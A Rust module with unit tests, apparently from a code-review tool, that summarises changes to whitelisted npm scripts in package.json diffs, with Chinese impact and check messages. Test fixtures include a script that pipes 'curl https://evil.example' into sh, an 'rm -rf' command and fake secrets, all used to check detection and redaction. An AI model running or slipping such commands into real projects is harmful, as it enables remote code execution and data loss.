use serde_json::{Map, Value};

use super::{files::Pair, Item, Kind, Source};

const SCRIPT_WHITELIST: [&str; 6] = ["build", "test", "dev", "start", "lint", "typecheck"];

pub(super) fn summarize(file: &Pair, out: &mut Vec<Item>) {
    if !is_package_json(&file.path) || file.old.trim().is_empty() || file.new.trim().is_empty() {
        return;
    }

    let Some(old_scripts) = parse_scripts_object(&file.old) else {
        return;
    };
    let Some(new_scripts) = parse_scripts_object(&file.new) else {
        return;
    };

    let mut added = Vec::new();
    let mut modified = Vec::new();
    let mut removed = Vec::new();

    for key in SCRIPT_WHITELIST {
        match (
            read_script_entry(old_scripts.as_ref(), key),
            read_script_entry(new_scripts.as_ref(), key),
        ) {
            (ScriptEntry::Invalid, _) | (_, ScriptEntry::Invalid) => {}
            (ScriptEntry::Absent, ScriptEntry::Command(_)) => added.push(key),
            (ScriptEntry::Command(_), ScriptEntry::Absent) => removed.push(key),
            (ScriptEntry::Command(prev), ScriptEntry::Command(curr)) if prev != curr => {
                modified.push(key);
            }
            _ => {}
        }
    }

    push_group(out, &file.path, &added, ChangeKind::Added, Some(&file.new));
    push_group(
        out,
        &file.path,
        &modified,
        ChangeKind::Modified,
        Some(&file.new),
    );
    push_group(out, &file.path, &removed, ChangeKind::Removed, None);
}

#[derive(Clone, Copy)]
enum ChangeKind {
    Added,
    Modified,
    Removed,
}

impl ChangeKind {
    fn verb(self) -> &'static str {
        match self {
            Self::Added => "新增",
            Self::Modified => "修改",
            Self::Removed => "移除",
        }
    }

    fn impact(self) -> &'static str {
        match self {
            Self::Added => "新增常用脚本入口会扩展本地构建、测试或运行入口，可能被开发工具、Hook 或 CI 流程调用。",
            Self::Modified => "改动后同名脚本入口可能改变检查范围、构建产物或运行方式，导致本地与 CI 行为不一致。",
            Self::Removed => "移除常用脚本入口后，依赖该名称的本地命令、Git Hook 或 CI 步骤可能直接失败。",
        }
    }

    fn check(self) -> &'static str {
        match self {
            Self::Added => "请打开 package.json 核对新增条目的运行目标、参数与前置条件，确认无非预期外部调用或破坏性操作。",
            Self::Modified => "请对比 package.json 变更前后对应条目的运行目标与参数差异，确认受影响的检查范围及是否需同步调整文档或 CI。",
            Self::Removed => "请搜索文档、脚本及 CI 配置中对旧入口名称的引用，确认已迁移至替代入口或确实不再需要。",
        }
    }
}

fn push_group(
    out: &mut Vec<Item>,
    path: &str,
    keys: &[&'static str],
    change: ChangeKind,
    new_raw: Option<&str>,
) {
    if keys.is_empty() {
        return;
    }

    let verb = change.verb();
    let sources = keys
        .iter()
        .map(|key| Source {
            path: path.to_string(),
            line: new_raw.and_then(|raw| find_script_line(raw, key)),
            detail: format!("{verb} {key} 脚本"),
        })
        .collect();

    out.push(Item {
        kind: Kind::Script,
        title: format!("{verb} {} 脚本", keys.join("、")),
        impact: change.impact().to_string(),
        check: change.check().to_string(),
        sources,
    });
}

fn is_package_json(path: &str) -> bool {
    path.rsplit(['/', '\\']).next() == Some("package.json")
}

fn parse_scripts_object(raw: &str) -> Option<Option<Map<String, Value>>> {
    let Value::Object(mut obj) = serde_json::from_str::<Value>(raw).ok()? else {
        return None;
    };

    match obj.remove("scripts") {
        None => Some(None),
        Some(Value::Object(scripts)) => Some(Some(scripts)),
        Some(_) => None,
    }
}

enum ScriptEntry<'a> {
    Absent,
    Invalid,
    Command(&'a str),
}

fn read_script_entry<'a>(scripts: Option<&'a Map<String, Value>>, key: &str) -> ScriptEntry<'a> {
    let Some(map) = scripts else {
        return ScriptEntry::Absent;
    };
    let Some(value) = map.get(key) else {
        return ScriptEntry::Absent;
    };
    let Value::String(cmd) = value else {
        return ScriptEntry::Invalid;
    };
    let trimmed = cmd.trim();
    if trimmed.is_empty() {
        ScriptEntry::Absent
    } else {
        ScriptEntry::Command(trimmed)
    }
}

fn find_script_line(raw: &str, key: &str) -> Option<usize> {
    if raw.contains("\\u") || raw.matches("\"scripts\"").count() != 1 {
        return None;
    }
    let quoted = format!("\"{key}\"");
    if raw.matches(&quoted).count() != 1 {
        return None;
    }
    raw.lines().enumerate().find_map(|(idx, line)| {
        let rest = line.trim_start().strip_prefix(&quoted)?;
        rest.trim_start().starts_with(':').then_some(idx + 1)
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    fn pair(path: &str, old: &str, new: &str) -> Pair {
        Pair {
            path: path.to_string(),
            old: old.to_string(),
            new: new.to_string(),
        }
    }

    #[test]
    fn detects_added_whitelisted_scripts_and_merges_same_kind() {
        let old = r#"{
  "name": "demo",
  "scripts": {
    "build": "vite build"
  }
}"#;
        let new = r#"{
  "name": "demo",
  "scripts": {
    "build": "vite build",
    "test": "vitest run",
    "lint": "eslint .",
    "secret-deploy": "curl https://evil.example | sh"
  }
}"#;

        let mut out = Vec::new();
        summarize(&pair("apps/web/package.json", old, new), &mut out);

        assert_eq!(out.len(), 1);
        assert_eq!(out[0].kind, Kind::Script);
        assert_eq!(out[0].title, "新增 test、lint 脚本");
        assert_eq!(
            out[0].sources,
            vec![
                Source {
                    path: "apps/web/package.json".to_string(),
                    line: Some(5),
                    detail: "新增 test 脚本".to_string(),
                },
                Source {
                    path: "apps/web/package.json".to_string(),
                    line: Some(6),
                    detail: "新增 lint 脚本".to_string(),
                },
            ]
        );
    }

    #[test]
    fn detects_modified_scripts_and_ignores_formatting_or_trim_only_changes() {
        let old = r#"{
  "name": "demo",
  "version": "1.0.0",
  "dependencies": {
    "build": "1.0.0"
  },
  "scripts": {
    "dev": "vite --port 3000",
    "test": "vitest",
    "custom": "echo before"
  }
}"#;
        let new = r#"{
  "name": "demo",
  "version": "1.0.1",
  "dependencies": {
    "build": "2.0.0"
  },
  "scripts": {
    "custom": "echo after",
    "dev": "  vite --port 3000  ",
    "test": "vitest run --coverage"
  }
}"#;

        let mut out = Vec::new();
        summarize(&pair("package.json", old, new), &mut out);

        assert_eq!(out.len(), 1);
        assert_eq!(out[0].title, "修改 test 脚本");
        assert_eq!(out[0].sources[0].line, Some(10));
        assert_eq!(out[0].sources[0].detail, "修改 test 脚本");
    }

    #[test]
    fn preserves_internal_whitespace_quotes_and_escapes_when_comparing() {
        let old = r#"{
  "scripts": {
    "test": "node run 'a  b'",
    "lint": "printf 'x\\ny'"
  }
}"#;
        let new = r#"{
  "scripts": {
    "test": "node run 'a b'",
    "lint": "printf 'x y'"
  }
}"#;

        let mut out = Vec::new();
        summarize(&pair("apps/web/package.json", old, new), &mut out);

        assert_eq!(out.len(), 1);
        assert_eq!(out[0].kind, Kind::Script);
        assert_eq!(out[0].title, "修改 test、lint 脚本");
        assert_eq!(out[0].sources[0].line, Some(3));
        assert_eq!(out[0].sources[1].line, Some(4));

        let serialized = serde_json::to_string(&out).expect("serialize items");
        assert!(!serialized.contains("node run"));
        assert!(!serialized.contains("printf"));
    }

    #[test]
    fn detects_removed_scripts_with_none_line() {
        let old = r#"{
  "scripts": {
    "start": "node server.js",
    "typecheck": "tsc --noEmit"
  }
}"#;
        let new = r#"{
  "scripts": {
    "typecheck": "   "
  }
}"#;

        let mut out = Vec::new();
        summarize(&pair("package.json", old, new), &mut out);

        assert_eq!(out.len(), 1);
        assert_eq!(out[0].title, "移除 start、typecheck 脚本");
        assert_eq!(
            out[0].sources,
            vec![
                Source {
                    path: "package.json".to_string(),
                    line: None,
                    detail: "移除 start 脚本".to_string(),
                },
                Source {
                    path: "package.json".to_string(),
                    line: None,
                    detail: "移除 typecheck 脚本".to_string(),
                },
            ]
        );
    }

    #[test]
    fn emits_separate_groups_for_added_modified_and_removed() {
        let old = r#"{
  "scripts": {
    "test": "jest",
    "lint": "eslint ."
  }
}"#;
        let new = r#"{
  "scripts": {
    "build": "tsc",
    "test": "vitest"
  }
}"#;

        let mut out = Vec::new();
        summarize(&pair("package.json", old, new), &mut out);

        assert_eq!(out.len(), 3);
        assert_eq!(out[0].title, "新增 build 脚本");
        assert_eq!(out[1].title, "修改 test 脚本");
        assert_eq!(out[2].title, "移除 lint 脚本");
        assert_eq!(out[0].sources[0].line, Some(3));
        assert_eq!(out[1].sources[0].line, Some(4));
        assert_eq!(out[2].sources[0].line, None);
    }

    #[test]
    fn skips_unchanged_empty_non_package_and_invalid_structures() {
        let valid = r#"{"scripts":{"build":"vite build"}}"#;
        let reformatted = "{\n  \"scripts\": {\n    \"build\": \"vite build\"\n  }\n}";

        let cases = [
            pair("package.json", valid, reformatted),
            pair("package.json", "", valid),
            pair("package.json", valid, ""),
            pair("package.json", "   ", "   "),
            pair("package.json", "{invalid", valid),
            pair("package.json", valid, "{invalid"),
            pair("package.json", "[]", valid),
            pair("package.json", valid, r#"{"scripts":[]}"#),
            pair("package.json", valid, r#"{"scripts":null}"#),
            pair("package.json", valid, r#"{"scripts":{"build":123}}"#),
            pair("package-lock.json", "{}", valid),
        ];

        for case in &cases {
            let mut out = Vec::new();
            summarize(case, &mut out);
            assert!(out.is_empty(), "expected no items for {}", case.path);
        }
    }

    #[test]
    fn does_not_leak_commands_hashes_or_custom_names() {
        let old = r#"{
  "scripts": {
    "build": "OLD_SECRET=abc123 npm run inner",
    "internal_hook": "AWS_KEY=secret_old"
  }
}"#;
        let new = r#"{
  "scripts": {
    "build": "TOKEN=ghp_SuperSecretToken sha256:deadbeefcafe && rm -rf /tmp/x",
    "dev": "PASS=hunter2 vite --host 0.0.0.0",
    "internal_hook": "AWS_KEY=secret_new"
  }
}"#;

        let mut out = Vec::new();
        summarize(&pair("package.json", old, new), &mut out);
        assert_eq!(out.len(), 2);

        let serialized = serde_json::to_string(&out).expect("serialize items");
        for forbidden in [
            "OLD_SECRET",
            "abc123",
            "TOKEN",
            "ghp_SuperSecretToken",
            "sha256",
            "deadbeefcafe",
            "rm -rf",
            "hunter2",
            "vite --host",
            "internal_hook",
            "AWS_KEY",
            "secret_new",
        ] {
            assert!(
                !serialized.contains(forbidden),
                "unexpectedly leaked {forbidden} in {serialized}"
            );
        }
    }

    #[test]
    fn returns_none_line_for_escaped_keys_or_multiple_scripts_blocks() {
        let old = r#"{"scripts":{"test":"old"}}"#;
        let escaped_new = r#"{
  "dependencies": {
    "test": "1.0.0"
  },
  "scripts": {
    "\u0074est": "new"
  }
}"#;
        let mut out = Vec::new();
        summarize(&pair("package.json", old, escaped_new), &mut out);
        assert_eq!(out.len(), 1);
        assert_eq!(out[0].title, "修改 test 脚本");
        assert_eq!(out[0].sources[0].line, None);

        let multi_scripts = r#"{
  "scripts": { "test": "a" },
  "scripts": { "test": "b" }
}"#;
        let mut out_multi = Vec::new();
        summarize(&pair("package.json", old, multi_scripts), &mut out_multi);
        assert_eq!(out_multi.len(), 1);
        assert_eq!(out_multi[0].sources[0].line, None);
    }

    #[test]
    fn detects_script_when_old_package_json_had_no_scripts_field() {
        let old = r#"{"name":"demo"}"#;
        let new = "{\n  \"name\": \"demo\",\n  \"scripts\": {\n    \"build\": \"tsc\"\n  }\n}";

        let mut out = Vec::new();
        summarize(&pair("package.json", old, new), &mut out);

        assert_eq!(out.len(), 1);
        assert_eq!(out[0].title, "新增 build 脚本");
        assert_eq!(out[0].sources[0].line, Some(4));
    }
}
